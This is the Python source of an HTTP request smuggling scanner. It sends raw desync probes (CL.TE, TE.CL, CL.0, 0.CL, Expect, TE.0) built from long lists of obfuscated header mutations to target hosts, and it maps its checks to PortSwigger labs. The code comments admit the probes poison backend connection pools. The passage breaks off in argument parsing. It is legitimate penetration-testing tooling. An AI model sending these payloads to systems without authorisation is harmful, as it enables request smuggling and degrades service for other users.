import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
import argparse
import socket
import ssl
import time
import os
from tqdm import tqdm
import signal
import contextlib
import re

BLUE, RED, GREEN, RESET = '\033[94m', '\033[91m', '\033[92m', '\033[0m'
DEFAULT_METHOD = "POST"
ALL_METHODS = ["POST", "GET", "OPTIONS", "PUT", "DELETE", "PATCH"]
DEFAULT_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3"

def make_url(host, path=""):
    """Build URL with scheme and port."""
    default_port = 443 if scheme == "https" else 80
    if target_port != default_port:
        return f"{scheme}://{host}:{target_port}{path}"
    return f"{scheme}://{host}{path}"

# --- TE mutations: default (common bypasses) ---
TE_DEFAULT = [
        "Transfer-Encoding: chunked\r\n",
        "Transfer-Encoding : chunked\r\n",                # space before colon
        "Transfer-Encoding: chunked \r\n",                # trailing space
        "Transfer-Encoding: \tchunked\r\n",               # tab before value
        " Transfer-Encoding: chunked\r\n",                # leading space
        "X: X\nTransfer-Encoding: chunked\r\n",           # header injection
        "Transfer-Encoding: \nchunked\r\n",               # newline after colon
        "Transfer-Encoding\n: chunked\r\n",               # newline before colon
        "transfer-encoding: chunked\r\n",                 # lowercase
        "TRANSFER-ENCODING: chunked\r\n",                 # uppercase
        "Transfer-Encoding: chunked\r\n"
        "Transfer-Encoding: cooked\r\n",                  # duplicate (intentional concat)
    ]

# --- TE mutations: exhaustive additions (defparam-style + exotic) ---
TE_EXTRA = [
        # case variations
        "TrAnSfEr-ENCodIng: chunked\r\n",
        "tRanSfeR-encoDinG: chunked\r\n",
        "TRANSFER-encoding: chunked\r\n",
        # invalid/confusing values
        "Transfer-Encoding: xchunked\r\n",
        "Transfer-Encoding: chunk\r\n",                   # truncated
        "Transfer-Encoding: chunked, cow\r\n",            # comma-separated
        "Transfer-Encoding: cow, chunked\r\n",            # reverse comma
        "Transfer-Encoding: cow chunked bar\r\n",         # nested values
        "Transfer-Encoding: \"chunked\"\r\n",             # quoted
        "Transfer-Encoding: 'chunked'\r\n",               # single-quoted
        # header name manipulation (defparam)
        "Transfer_Encoding: chunked\r\n",                 # underscore
        "Transfer Encoding: chunked\r\n",                 # space in name
        "Content-Encoding: chunked\r\n",                  # wrong header name
        # tab/whitespace variations
        "Transfer-Encoding\t:\tchunked\r\n",              # tabs around colon
        "Transfer-Encoding:  chunked\r\n",                # double space
        # exotic line ending / injection patterns
        "Transfer-Encoding: chunked\nX: X\r\n",
        "Transfer-Encoding: chunked\nX: X\n",
        "Transfer-Encoding: chunked\nX: X\n\n",
        # control char injections (defparam)
        "Transfer-Encoding:\x0Bchunked\r\n",              # vertical tab
        "Transfer-Encoding:\xFFchunked\r\n",              # 0xFF prefix
        "Transfer-Encoding: ch\x96nked\r\n",              # accented char in value
        "Transf\x82r-Encoding: chunked\r\n",              # accented char in name
        "Transfer-Encoding: chunked\r",                    # CR only (no LF)
        "Transfer-Encoding: chunked\t\r\n",               # tab suffix
        "Transfer\r-Encoding: chunked\r\n",               # CR in name
        # reverse dual TE
        "Transfer-Encoding: cow\r\n"
        "Transfer-Encoding: chunked\r\n",                 # reverse order duplicate
    ]

TE_HEADERS_VARIATIONS = list(TE_DEFAULT)

# --- CL mutations: default (common bypasses) ---
CL_DEFAULT = [
        "Content-Length: 30\r\n",
        "Content-Length : 30\r\n",                         # space before colon
        "Content-Length: 30\r\n"
        "Content-Length: 0\r\n",                           # duplicate CL+0 (intentional concat)
        "Content-Length: 0\r\n"
        "Content-Length: 30\r\n",                           # duplicate 0+CL (intentional concat)
        "Content-Length: \t30\r\n",                        # tab before value
        " Content-Length: 30\r\n",                         # leading space
        "X: X\nContent-Length: 30\r\n",                    # header injection
        "Content-Length\n: 30\r\n",                        # newline before colon
        "CONTENT-LENGTH: 30\r\n",                          # uppercase
    ]

# --- CL mutations: exhaustive additions ---
CL_EXTRA = [
        "Content-Length: 30\r\n"
        "Content-Length: 30\r\n",                           # duplicate same value (intentional concat)
        "Content-Length: 30\nX: X\r\n",                    # injection after CL
        "Content-Length:\n 30\r\n",                        # newline after colon
        "cOnTeNt-LeNgTh: 30\r\n",                         # mixed case
        # defparam-style additions
        "Content_Length: 30\r\n",                           # underscore
        "Content Length: 30\r\n",                           # space in name
        "Content-Length\t:\t30\r\n",                       # tabs around colon
        "Content-Length:  30\r\n",                          # double space
        "Content-Length:\x0B30\r\n",                       # vertical tab
        "Content-Length:\xFF30\r\n",                       # 0xFF prefix
        "Content-Length: 30\r",                             # CR only
        "Content-Length: 30\t\r\n",                        # tab suffix
    ]

CL_HEADERS_VARIATIONS = list(CL_DEFAULT)

EXPECT_HEADERS_VARIATIONS = [
        "Expect: 100-continue\r\n",           # vanilla (RFC 7231)
        "Expect: y 100-continue\r\n",         # obfuscated — bypassed GitLab
        "Expect: x 100-continue\r\n",         # obfuscated — PortSwigger variant
        "Expect: 100-Continue\r\n",           # case variation in value
        "EXPECT: 100-continue\r\n",           # uppercase header name
        "expect: 100-continue\r\n",           # lowercase header name
        "Expect : 100-continue\r\n",          # space before colon
        "Expect:\t100-continue\r\n",          # tab before value
        " Expect: 100-continue\r\n",          # leading space
        "Expect: 100-continue\r\n"
        "Expect: garbage\r\n",               # duplicate (intentional concatenation)
    ]

# Chunk framing variations for --chunk-ext
# Applied to terminal chunk (0\r\n) and chunk size lines
# Each entry is (terminal_chunk, description) — replaces "0\r\n\r\n" in payloads
CHUNK_EXT_TERMINAL = [
        ("0;\r\n\r\n",           "bare semicolon"),
        ("0;ext\r\n\r\n",       "extension without value"),
        ("0;foo=bar\r\n\r\n",   "extension with key=value"),
        ("0 \r\n\r\n",          "space after zero"),
        ("0\t\r\n\r\n",         "tab after zero"),
        ("00\r\n\r\n",          "double zero"),
    ]


# check if TRACE is enabled on target host (almost unrelated but very interesting if enabled)
def trace(host, user_agent):
    headers = {"User-Agent": f"{user_agent}", "X_test": "test"}
    url = make_url(host)
    r = requests.request("TRACE", url, headers=headers, verify=False)
    r2 = requests.get(url, headers=headers, verify=False)
    if r.status_code == 200 and r2.text != r.text and "X_test" in r.text:
        print_and_save_to_file(f"{RED}[!]{RESET} TRACE is enabled on the host {host}")
        print_and_save_to_file(f"{RED}[!]{RESET} TRACE response: \n"+r.text)
    else:
        print_and_save_to_file(f"{GREEN}[+]{RESET} TRACE is disabled on the host -", r.status_code)
    r3 = requests.request("FOO", url, headers=headers, verify=False)
    if r3.text == r2.text:
        print_and_save_to_file(f"{GREEN}[+]{RESET} Be careful, the host treats unknown methods as GET")

# Health check: verify host is reachable before starting any scan.
# Strict: requires 2xx/3xx to proceed. Called once at the beginning.
def health_check(host):
    try:
        r = requests.get(make_url(host), timeout=5, verify=False)
        if r.status_code in range(200, 400):
            print_and_save_to_file(f"{GREEN}[+]{RESET} Health check: Host is up - {r.status_code}")
            return True
        else:
            print_and_save_to_file(f"{RED}[!]{RESET} Health check: Host returned {r.status_code} — not usable")
            return False
    except requests.exceptions.ConnectionError:
        print_and_save_to_file(f"{RED}[!]{RESET} Health check: Host is down (connection error)")
        return False
    except requests.exceptions.ReadTimeout:
        print_and_save_to_file(f"{RED}[!]{RESET} Health check: Host is not responding (timeout)")
        return False

# Sanity check: verify backend connection pool is clean between detection variations.
# Drains residual poisoning from previous smuggling attempts.
# More tolerant than health_check: retries on 404 (pool poisoning) and 5xx.
def sanity_check(host):
    drain_attempts = 5  # send up to 5 requests to purge poisoned backend connections
    for i in range(drain_attempts):
        try:
            r = requests.get(make_url(host), timeout=2, verify=False)
            if r.status_code in range(200, 400):
                # Host is up, got a normal response (2xx or 3xx redirect)
                return True
            elif r.status_code == 404:
                # Likely residual poisoning from a previous smuggling attempt —
                # the frontend reused a poisoned backend connection.
                # Send more clean requests to drain the pool.
                print_and_save_to_file(f"{GREEN}[+]{RESET} Sanity check: 404 — draining poisoned connection pool ({i+1}/{drain_attempts})")
                continue
            elif r.status_code >= 500:
                # 5xx — backend might be overloaded by our requests, retry
                print_and_save_to_file(f"{GREEN}[+]{RESET} Sanity check: {r.status_code} — backend may be recovering ({i+1}/{drain_attempts})")
                continue
            else:
                # 400 etc. — host is up but behaving unexpectedly
                return True
        except requests.exceptions.ConnectionError:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Sanity check: Host is down (connection error)")
            return False
        except requests.exceptions.ReadTimeout:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Sanity check: Host is slow (timeout)")
            continue  # retry, don't give up immediately
    # All drain attempts returned 404 or timed out — pool is severely poisoned or host is broken
    print_and_save_to_file(f"{GREEN}[+]{RESET} Sanity check: could not get clean response after {drain_attempts} attempts")
    return False

# Send the request and return True if we get a 404 on the second request (normal one)
# Repeats spam_count times per call for timing-dependent desyncs
def send_and_return_true_if_404(host, request):
    for _ in range(spam_count):
        try:
            wrapped_socket = prepare_socket(host)
            wrapped_socket.send(request.encode())
            wrapped_socket.close()
            response_2 = requests.get(make_url(host), timeout=socket_timeout, verify=False)
            if response_2.status_code == 404:
                return True
        except (requests.exceptions.ReadTimeout, TimeoutError):
            continue
    return False

# Detect CL.TE vulnerabilities (no probs, directly 404 detection method)
def detect_clte(host, user_agent):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of CL.TE")
    found = False
    base_request = (
        f"{method} / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {user_agent}\r\n"
        f"{get_custom_headers()}"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 35\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        "0\r\n"
        "\r\n"
        "GET /404 HTTP/1.1\r\n"
        "X-Ignore: X"
    )
    for te_header in TE_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing CL.TE with header: {repr(te_header)}")
        request = base_request.replace("Transfer-Encoding: chunked\r\n", te_header)
        if send_and_return_true_if_404(host, request):
            found = True
            print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to CL.TE attack with header {repr(te_header)}:")
            print_attack_with_n_r(request)
    # Pass 2: chunk extension variations (vanilla TE header + exotic chunk framing)
    # CL must be recalculated: original terminal "0\r\n\r\n" is 5 bytes,
    # each variant has different length → CL changes accordingly
    if chunk_ext:
        smuggled = "GET /404 HTTP/1.1\r\nX-Ignore: X"
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing CL.TE chunk extension variations")
        for terminal, desc in CHUNK_EXT_TERMINAL:
            if not sanity_check(host):
                return found
            print_and_save_to_file(f"{GREEN}[+]{RESET} Testing CL.TE chunk-ext: {desc}")
            body = terminal + smuggled
            request = (
                f"{method} / HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"User-Agent: {user_agent}\r\n"
                f"{get_custom_headers()}"
                "Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: {len(body)}\r\n"
                "Transfer-Encoding: chunked\r\n"
                "\r\n"
                + body
            )
            if send_and_return_true_if_404(host, request):
                found = True
                print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to CL.TE with chunk extension ({desc}):")
                print_attack_with_n_r(request)
    return found

# Detect TE.CL vulnerabilities (no probs, directly 404 detection method)
def detect_tecl(host, user_agent):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of TE.CL")
    found = False
    base_request = (
        f"{method} / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {user_agent}\r\n"
        f"{get_custom_headers()}"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 4\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        "5e\r\n"
        f"{method} /404 HTTP/1.1\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 15\r\n"
        "\r\n"
        "x=1\r\n"
        "0\r\n"
        "\r\n"
    )
    for te_header in TE_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.CL with header: {repr(te_header)}")
        request = base_request.replace("Transfer-Encoding: chunked\r\n", te_header)
        if send_and_return_true_if_404(host, request):
            found = True
            print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to TE.CL attack with header {repr(te_header)}:")
            print_attack_with_n_r(request)
    # Pass 2: chunk extension variations on terminal chunk
    if chunk_ext:
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.CL chunk extension variations")
        for terminal, desc in CHUNK_EXT_TERMINAL:
            if not sanity_check(host):
                return found
            print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.CL chunk-ext: {desc}")
            request = base_request.replace("0\r\n\r\n", terminal)
            if send_and_return_true_if_404(host, request):
                found = True
                print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to TE.CL with chunk extension ({desc}):")
                print_attack_with_n_r(request)
    return found


# Detect CL0 vulnerabilities
def detect_cl0(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of CL0")
    found = False
    base_request = (
        f"{method} /"+endpoint+" HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {user_agent}\r\n"
        f"{get_custom_headers()}"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 30\r\n"
        "\r\n"
        "GET /404 HTTP/1.1\r\n"
        "X-Ignore: X"
    )
    for cl_header in CL_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing CL0 with header: {repr(cl_header)}")
        request = base_request.replace("Content-Length: 30\r\n", cl_header)
        if send_and_return_true_if_404(host, request):
            found = True
            print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to CL0 attack with header {repr(cl_header)}:")
            print_attack_with_n_r(request)
    return found

# Detect 0CL vulnerabilities
def _0CL_detection(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of 0CL")
    second_request = (
            "GET / HTTP/1.1\r\n"
            "X: yGET /404 HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            "\r\n"
    )
    # Backend reads 20 bytes from second_request as body for first request:
    #   "GET / HTTP/1.1\r\nX: y" (20 bytes)
    # Remaining bytes form the smuggled request:
    #   "GET /404 HTTP/1.1\r\nHost: ...\r\n\r\n"
    body_len = 20

    found = False
    for cl_header in CL_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing 0CL with header: {repr(cl_header)}")
        # Replace CL value (30) with body_len (20) in the variation string only
        cl_adjusted = cl_header.replace("30", str(body_len))
        first_request = (
            f"{method} /{endpoint} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"User-Agent: {user_agent}\r\n"
            f"{get_custom_headers()}"
            f"{cl_adjusted}"
            "\r\n"
        )
        # Both requests must be sent on the same TCP connection:
        # the backend waits for body bytes from the first request,
        # so the second request on the same connection gets consumed as body
        for _ in range(spam_count):
            wrapped_socket = prepare_socket(host)
            wrapped_socket.sendall(first_request.encode())
            first_response = b""
            timed_out = False
            while True:
                try:
                    data = wrapped_socket.recv(4096)
                    first_response += data
                    if not data or data.endswith(b"\r\n\r\n"):
                        break
                except TimeoutError:
                    timed_out = True
                    break
            # If recv timed out without any response, the frontend is processing
            # our CL header (waiting for body) — this means it's NOT a 0.CL vuln
            if timed_out and not first_response:
                print_and_save_to_file(f"{GREEN}[+]{RESET} Frontend processes this CL header (timeout, no response) — skipping")
                wrapped_socket.close()
                break
            wrapped_socket.sendall(second_request.encode())
            second_response = b""
            while True:
                try:
                    data = wrapped_socket.recv(4096)
                    second_response += data
                    if not data or data.endswith(b"\r\n\r\n"):
                        break
                except TimeoutError:
                    break
            wrapped_socket.close()
            # Analyze response of second request : is it a 404 ?
            second_response = extract_response(second_response)
            if "404" in second_response[:13]:
                found = True
                print_and_save_to_file(f"{RED}[!]{RESET} {host} is vulnerable to 0CL attack with header {repr(cl_header)}:")
                print_attack_with_n_r(first_request)
                print_attack_with_n_r(second_request)
                break  # found for this variation, stop spamming
    return found


# Detect Expect-based desync (0.CL via Expect: 100-continue)
# CVE-2025-32094 (Akamai), T-Mobile $12k bounty, GitLab
# Frontend "forgets" body after non-100 response → body becomes new request
def detect_expect(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of Expect-based desync")
    found = False

    smuggled_body = (
        "GET /404 HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "\r\n"
    )
    body_len = len(smuggled_body)

    base_request_headers = (
        f"{method} /{endpoint} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {user_agent}\r\n"
        f"{get_custom_headers()}"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {body_len}\r\n"
        "Expect: 100-continue\r\n"
        "\r\n"
    )

    for expect_header in EXPECT_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing Expect desync with header: {repr(expect_header)}")
        request_headers = base_request_headers.replace("Expect: 100-continue\r\n", expect_header)

        for _ in range(spam_count):
            try:
                wrapped_socket = prepare_socket(host)

                # Step 1: send headers only (no body)
                wrapped_socket.sendall(request_headers.encode())

                # Step 2: read first response
                first_response = b""
                while True:
                    try:
                        data = wrapped_socket.recv(4096)
                        first_response += data
                        if not data or data.endswith(b"\r\n\r\n"):
                            break
                    except TimeoutError:
                        break

                first_status = extract_response(first_response)

                # If server sent 100 Continue, it handles Expect correctly — not vulnerable
                if "100" in first_status[:13]:
                    wrapped_socket.close()
                    break  # skip this variation entirely

                # Step 3: server responded without 100 — send body (smuggled request)
                wrapped_socket.sendall(smuggled_body.encode())

                # Step 4: read second response
                second_response = b""
                while True:
                    try:
                        data = wrapped_socket.recv(4096)
                        second_response += data
                        if not data or data.endswith(b"\r\n\r\n"):
                            break
                    except TimeoutError:
                        break

                wrapped_socket.close()
                second_status = extract_response(second_response)

                if "404" in second_status[:13]:
                    found = True
                    print_and_save_to_file(f"{RED}[!]{RESET} {host} is vulnerable to Expect-based desync with header {repr(expect_header)}:")
                    print_attack_with_n_r(request_headers + smuggled_body)
                    break  # found for this variation, move to next
            except (ConnectionError, OSError):
                continue

    return found


# Detect TE.0 vulnerabilities
# Frontend processes TE (dechunks), backend ignores body entirely (early response)
# Dechunked body stays in backend connection buffer → smuggling
def detect_te0(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of TE.0")
    found = False
    smuggled = (
        "GET /404 HTTP/1.1\r\n"
        "X-Ignore: X"
    )
    smuggled_len = len(smuggled)
    smuggled_hex = hex(smuggled_len)[2:]
    base_request = (
        f"{method} /{endpoint} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {user_agent}\r\n"
        f"{get_custom_headers()}"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        f"{smuggled_hex}\r\n"
        f"{smuggled}\r\n"
        "0\r\n"
        "\r\n"
    )
    for te_header in TE_HEADERS_VARIATIONS:
        if not sanity_check(host):
            return found
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.0 with header: {repr(te_header)}")
        request = base_request.replace("Transfer-Encoding: chunked\r\n", te_header)
        if send_and_return_true_if_404(host, request):
            found = True
            print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to TE.0 attack with header {repr(te_header)}:")
            print_attack_with_n_r(request)
    # Pass 2: chunk extension variations on terminal chunk
    if chunk_ext:
        print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.0 chunk extension variations")
        for terminal, desc in CHUNK_EXT_TERMINAL:
            if not sanity_check(host):
                return found
            print_and_save_to_file(f"{GREEN}[+]{RESET} Testing TE.0 chunk-ext: {desc}")
            request = base_request.replace("0\r\n\r\n", terminal)
            if send_and_return_true_if_404(host, request):
                found = True
                print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to TE.0 with chunk extension ({desc}):")
                print_attack_with_n_r(request)
    return found


# ---------------
# --- HELPERS ---
# ---------------


# Clean host string from URL to just hostname (used in main)
def clean_host_str(host):
    host = host.replace("https://", "").replace("http://", "")
    if host[-1:] == "/":
        host = host[:-1]
    return host

# Split host and endpoint if needed (used in main)
def host_or_endpoint(host):
    host = clean_host_str(host)
    if "/" in host:
        host, endpoint = host.split("/", 1)
        return host, endpoint
    else:
        return host, ""

# print banner
def print_banner():
    banner = r"""
  ██████  ███▄ ▄███▓ █    ██   ▄████   ▄████  ██▓    ▓█████  ██▀███  
▒██    ▒ ▓██▒▀█▀ ██▒ ██  ▓██▒ ██▒ ▀█▒ ██▒ ▀█▒▓██▒    ▓█   ▀ ▓██ ▒ ██▒
░ ▓██▄   ▓██    ▓██░▓██  ▒██░▒██░▄▄▄░▒██░▄▄▄░▒██░    ▒███   ▓██ ░▄█ ▒
  ▒   ██▒▒██    ▒██ ▓▓█  ░██░░▓█  ██▓░▓█  ██▓▒██░    ▒▓█  ▄ ▒██▀▀█▄  
▒██████▒▒▒██▒   ░██▒▒▒█████▓ ░▒▓███▀▒░▒▓███▀▒░██████▒░▒████▒░██▓ ▒██▒
▒ ▒▓▒ ▒ ░░ ▒░   ░  ░░▒▓▒ ▒ ▒  ░▒   ▒  ░▒   ▒ ░ ▒░▓  ░░░ ▒░ ░░ ▒▓ ░▒▓░
░ ░▒  ░ ░░  ░      ░░░▒░ ░ ░   ░   ░   ░   ░ ░ ░ ▒  ░ ░ ░  ░  ░▒ ░ ▒░
░  ░  ░  ░      ░    ░░░ ░ ░ ░ ░   ░ ░ ░   ░   ░ ░      ░     ░░   ░ 
      ░         ░      ░           ░       ░     ░  ░   ░  ░   ░     
"""
    print(banner)

# Helper to remove ANSI codes (for logs)
def remove_ansi(text):
    ansi_escape = re.compile(r'\x1B\[[0-?]*[ -/]*[@-~]')
    return ansi_escape.sub('', text)

# extract the first line of the response (status line)
def extract_response(response):
    try:
        response = response.decode()
    except UnicodeDecodeError:
        response = response.decode("ISO-8859-1")
    return response.split("\r\n")[0]

# Run a detection function with each HTTP method when --all-methods is active
def run_with_methods(detect_fn, *args):
    global method
    if not all_methods:
        return detect_fn(*args)
    found = False
    original_method = method
    for m in ALL_METHODS:
        method = m
        print_and_save_to_file(f"{GREEN}[>]{RESET} Testing with method: {BLUE}{m}{RESET}")
        if detect_fn(*args):
            found = True
    method = original_method
    return found

# Build custom headers string from --header arguments
def get_custom_headers():
    if not custom_headers:
        return ""
    return "".join(f"{h}\r\n" for h in custom_headers)

# Print the attack payload with explicit \r\n for copy/paste in burpsuite or similar
def print_attack_with_n_r(attack):
    print_and_save_to_file(f"{RED}[!]{RESET} Here is the request:","\n"+repr(attack).replace("\\n", "\\n\n").strip("'"))


# time limit to avoid weird behavior on some hosts
# --- Timer Unix (main thread only) ---
@contextlib.contextmanager
def time_limit(seconds: int):
    def _timeout_handler(signum, frame):
        raise TimeoutError("Host processing timed out")
    old_handler = signal.signal(signal.SIGALRM, _timeout_handler)
    signal.alarm(seconds)
    try:
        yield
    finally:
        signal.alarm(0)
        signal.signal(signal.SIGALRM, old_handler)

# Prepare a raw socket
def prepare_socket(host):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    if use_tls:
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        s = context.wrap_socket(s, server_hostname=host)
    s.connect((host, target_port))
    s.settimeout(socket_timeout)
    return s

# print, save to file and notify if needed
# in silent mode, only print/save lines with [!] or [>]
def print_and_save_to_file(*args):
    date = time.strftime("%Y-%m-%d", time.localtime())
    if not os.path.exists("logs"):
        os.mkdir("logs")
    raw_text = ' '.join([remove_ansi(str(arg)) for arg in args])
    colored_text = ' '.join([str(arg) for arg in args])
    if not silent:
        print(colored_text)
        with open(f"logs/smuggler2000_{date}.log", "a") as f:
            f.write(raw_text + "\n")
    else:
        if args and isinstance(args[0], str) and ("[!]" in args[0] or "[>]" in args[0]):
            print(colored_text)
            with open(f"logs/smuggler2000_{date}.log", "a") as f:
                f.write(raw_text + "\n")

# --- LAB VALIDATION ---

LAB_TYPES = {
    "clte": {
        "desc": "CL.TE basic / confirming / exploiting",
        "tests": ["clte"],
        "needs_endpoint": False,
        "portswigger": [
            "lab-basic-cl-te",
            "lab-confirming-cl-te-via-differential-responses",
            "lab-bypass-front-end-controls-cl-te",
            "lab-reveal-front-end-request-rewriting",
            "lab-capture-other-users-requests",
            "lab-deliver-reflected-xss",
        ],
    },
    "tecl": {
        "desc": "TE.CL basic / confirming / exploiting",
        "tests": ["tecl"],
        "needs_endpoint": False,
        "portswigger": [
            "lab-basic-te-cl",
            "lab-confirming-te-cl-via-differential-responses",
            "lab-bypass-front-end-controls-te-cl",
        ],
    },
    "tete": {
        "desc": "TE.TE obfuscation (tests CL.TE + TE.CL with all TE mutations)",
        "tests": ["clte", "tecl"],
        "needs_endpoint": False,
        "portswigger": ["lab-obfuscating-te-header"],
    },
    "cl0": {
        "desc": "CL.0 client-side desync",
        "tests": ["cl0"],
        "needs_endpoint": True,
        "portswigger": ["lab-cl-0-request-smuggling"],
    },
    "0cl": {
        "desc": "0.CL request smuggling",
        "tests": ["0cl"],
        "needs_endpoint": True,
        "portswigger": ["lab-request-smuggling-0cl-request-smuggling"],
    },
    "expect": {
        "desc": "Expect-based desync (0.CL via Expect: 100-continue)",
        "tests": ["expect"],
        "needs_endpoint": False,
        "portswigger": [],
    },
    "te0": {
        "desc": "TE.0 (backend ignores body entirely)",
        "tests": ["te0"],
        "needs_endpoint": False,
        "portswigger": [],
    },
    # Future HTTP/2 labs:
    # "h2cl": { "desc": "H2.CL downgrade smuggling", "tests": ["h2cl"], ... },
    # "h2te": { "desc": "H2.TE downgrade smuggling", "tests": ["h2te"], ... },
    # "h2crlf": { "desc": "HTTP/2 CRLF injection", "tests": ["h2crlf"], ... },
}

def run_lab(lab_type, host, endpoint, user_agent):
    """Run detection for a specific lab type, return True if vuln found."""
    lab = LAB_TYPES[lab_type]
    results = {}
    for test in lab["tests"]:
        if test == "clte":
            results["CL.TE"] = run_with_methods(detect_clte, host, user_agent)
        elif test == "tecl":
            results["TE.CL"] = run_with_methods(detect_tecl, host, user_agent)
        elif test == "cl0":
            results["CL.0"] = run_with_methods(detect_cl0, host, user_agent, endpoint)
        elif test == "0cl":
            results["0.CL"] = run_with_methods(_0CL_detection, host, user_agent, endpoint)
        elif test == "expect":
            results["Expect"] = run_with_methods(detect_expect, host, user_agent, endpoint)
        elif test == "te0":
            results["TE.0"] = run_with_methods(detect_te0, host, user_agent, endpoint)
    return results

def print_lab_list():
    """Print all available lab types."""
    print(f"\n{GREEN}[>]{RESET} Available lab types:\n")
    for name, lab in LAB_TYPES.items():
        endpoint_note = " (needs endpoint in URL)" if lab["needs_endpoint"] else ""
        print(f"  {BLUE}{name:6s}{RESET}  {lab['desc']}{endpoint_note}")
        for ps in lab["portswigger"]:
            print(f"           portswigger: {ps}")
    print(f"\n{GREEN}[>]{RESET} Usage: python smuggler2020.py --testlab <type> -u <lab-url>")
    print(f"{GREEN}[>]{RESET} Example: python smuggler2020.py --testlab clte -u https://LABID.web-security-academy.net\n")

def print_lab_results(results, lab_type):
    """Print PASS/FAIL banner for lab validation."""
    any_found = any(results.values())
    print(f"\n{'='*50}")
    print(f"  LAB VALIDATION: {lab_type.upper()}")
    print(f"{'='*50}")
    for test_name, found in results.items():
        status = f"{RED}VULN FOUND{RESET}" if found else f"{GREEN}NOT FOUND{RESET}"
        print(f"  {test_name:6s} : {status}")
    print(f"{'='*50}")
    if any_found:
        print(f"  Result: {RED}PASS{RESET} — vulnerability detected as expected")
    else:
        print(f"  Result: {BLUE}FAIL{RESET} — no vulnerability detected")
        print(f"  Check: is the lab still running? correct lab type?")
    print(f"{'='*50}\n")
    return any_found

def parse_args():
    parser = argparse.ArgumentParser(
        description="SMUGGLER - HTTP Request Smuggling tool\nAuthor: gobelinor"
    )
    parser.add_argument("-u", "--url", dest="url", help="Host to test")
    parser.add_argument("--clte", help="Detect CL.TE", action="store_true")
    parser.add_argument("--tecl", help="Detect TE.CL", action="store_true")
    parser.add_argument("--CL0", help="Detect CL0", action="store_true")
    parser.add_argument("--_0CL", help="Detect _0CL vulnerability", action="store_true")
    parser.add_argument("--expect", help="Detect Expect-based desync", action="store_true")
    parser.add_argument("--te0", help="Detect TE.0 (backend ignores body)", action="store_true")
    parser.add_argument("--all", help="Detect all vulnerabilities", action="store_true")
    parser.add_argument("--testlab", help="Lab validation mode (clte, tecl, tete, cl0, 0cl, expect, or 'list')")
    parser.add_argument("-l","--list", help="List txt file of hosts to test")
    parser.add_argument("-A", "--user-agent", default=DEFAULT_UA, help="User-Agent to use")
    parser.add_argument("--method", default=DEFAULT_METHOD, help="HTTP method to use")
    parser.add_argument("--all-methods", help="Test with all HTTP methods (GET, POST, PUT, DELETE, PATCH, OPTIONS)", action="store_true")
    parser.add_argument("--silent", help="Silent mode (only show findings and status)", action="store_true")
    parser.add_argument("--http", help="Use plain HTTP instead of HTTPS", action="store_true")
    parser.add_argument("--port", type=int, help="Target port (default: 443 for HTTPS, 80 for HTTP)")
    parser.add_argument("--spam", type=int, metavar="N", help="Repeat each test N times (for timing-dependent desyncs)")
    parser.add_argument("--timeout", type=int, default=5, metavar="N", help="Socket timeout in seconds (default: 5)")
    parser.add_argument("--header", action="append", metavar="'Name: value'", help="Add custom header to all requests (repeatable)")
    parser.add_argument("--exhaustive", help="Use extended mutation set (more TE/CL header variations)", action="store_true")
